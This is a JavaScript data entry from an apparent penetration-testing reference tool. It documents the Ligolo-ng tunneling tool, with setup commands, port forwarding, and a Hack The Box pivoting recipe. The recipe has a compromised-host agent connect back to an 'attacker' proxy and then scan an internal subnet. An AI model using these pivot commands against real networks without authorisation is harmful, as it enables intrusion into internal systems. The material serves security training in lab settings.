// ============================================================
// NullPath Tool — Ligolo-ng (Tier 2)
// ============================================================
import { ToolCategory, ToolTier, Difficulty, HTBFrequency } from '../schema.js';

export default {
  id: 'ligolo-ng',
  name: 'Ligolo-ng',
  category: ToolCategory.TUNNEL_PIVOT,
  tier: ToolTier.TIER_2,
  platforms: ['Linux', 'Windows'],
  website: 'https://github.com/nicocha30/ligolo-ng',
  github: 'https://github.com/nicocha30/ligolo-ng',

  whatItIs: {
    oneLiner: 'Modern tunneling tool — creates a tun interface for transparent pivoting.',
    longDescription: 'Ligolo-ng creates a virtual network interface on the attacker, making the internal network accessible as if you\'re directly connected. Unlike Chisel/SOCKS proxies, you don\'t need proxychains — tools work natively. Faster and more reliable than traditional tunneling.',
    keyCapabilities: [
      'Creates a tun interface — no proxychains needed',
      'Transparent routing to internal networks',
      'TLS-encrypted tunnel',
      'Multiple agent connections',
      'Port forwarding (listeners)',
      'Faster than SOCKS proxy-based tools',
    ],
  },

  installation: {
    methods: [
      { platform: 'Download', command: 'wget https://github.com/nicocha30/ligolo-ng/releases/latest/download/proxy_linux_amd64.tar.gz', notes: 'Proxy = attacker, Agent = target' },
    ],
    verifyCommand: './proxy -h',
    requiredPrivileges: 'Root on attacker (for tun interface)',
  },

  coreConcepts: [{ name: 'Components', items: [
    { flag: 'proxy', name: 'Proxy (Attacker)', description: 'Runs on attacker machine, creates tun interface', difficulty: Difficulty.BEGINNER },
    { flag: 'agent', name: 'Agent (Target)', description: 'Runs on compromised host, connects back to proxy', difficulty: Difficulty.BEGINNER },
    { flag: '-selfcert', name: 'Self-Signed Cert', description: 'Use auto-generated TLS cert', difficulty: Difficulty.BEGINNER },
    { flag: 'session', name: 'Session Select', description: 'Select active agent session', difficulty: Difficulty.BEGINNER },
    { flag: 'start', name: 'Start Tunnel', description: 'Activate the tunnel', difficulty: Difficulty.BEGINNER },
    { flag: 'listener_add', name: 'Add Listener', description: 'Port forward from agent to proxy', difficulty: Difficulty.INTERMEDIATE },
  ]}],

  beginnerUsage: [
    { title: 'Setup Tunnel', command: '# ATTACKER:\nsudo ip tuntap add user kali mode tun ligolo\nsudo ip link set ligolo up\n./proxy -selfcert -laddr 0.0.0.0:11601\n\n# TARGET:\n./agent -connect attacker:11601 -ignore-cert\n\n# In proxy console:\nsession  # select agent\nstart', explanation: 'Create tun interface, start proxy, connect agent, activate tunnel.' },
    { title: 'Route Internal Network', command: 'sudo ip route add 10.10.10.0/24 dev ligolo', explanation: 'Add route to internal network through the ligolo tun interface.' },
    { title: 'Port Forward (Listener)', command: '# In proxy console:\nlistener_add --addr 0.0.0.0:8080 --to 127.0.0.1:80 --tcp', explanation: 'Forward attacker:8080 to target\'s localhost:80.' },
  ],

  htbRecipes: [{
    name: 'Pivot to Internal Network',
    frequency: HTBFrequency.OCCASIONAL, difficulty: Difficulty.INTERMEDIATE,
    commands: [
      { step: 1, command: 'sudo ip tuntap add user kali mode tun ligolo && sudo ip link set ligolo up', description: 'Create tun interface' },
      { step: 2, command: './proxy -selfcert -laddr 0.0.0.0:11601', description: 'Start proxy' },
      { step: 3, command: './agent -connect attacker:11601 -ignore-cert', description: 'Connect agent from target' },
      { step: 4, command: 'sudo ip route add 172.16.0.0/24 dev ligolo', description: 'Route internal subnet' },
      { step: 5, command: 'nmap -sT -Pn 172.16.0.1-254', description: 'Scan internal network directly (no proxychains!)' },
    ],
    seenIn: ['Reddish', 'Vault'],
  }],

  commonMistakes: [
    { mistake: 'Forgetting to add routes', why: 'The tun interface exists but no traffic goes through without routes.', fix: 'Always: sudo ip route add SUBNET/CIDR dev ligolo after starting the tunnel.' },
  ],

  seeAlso: { tools: ['chisel', 'proxychains', 'sshuttle'], technologies: [], externalLinks: [{ name: 'Ligolo-ng GitHub', url: 'https://github.com/nicocha30/ligolo-ng' }] },
};
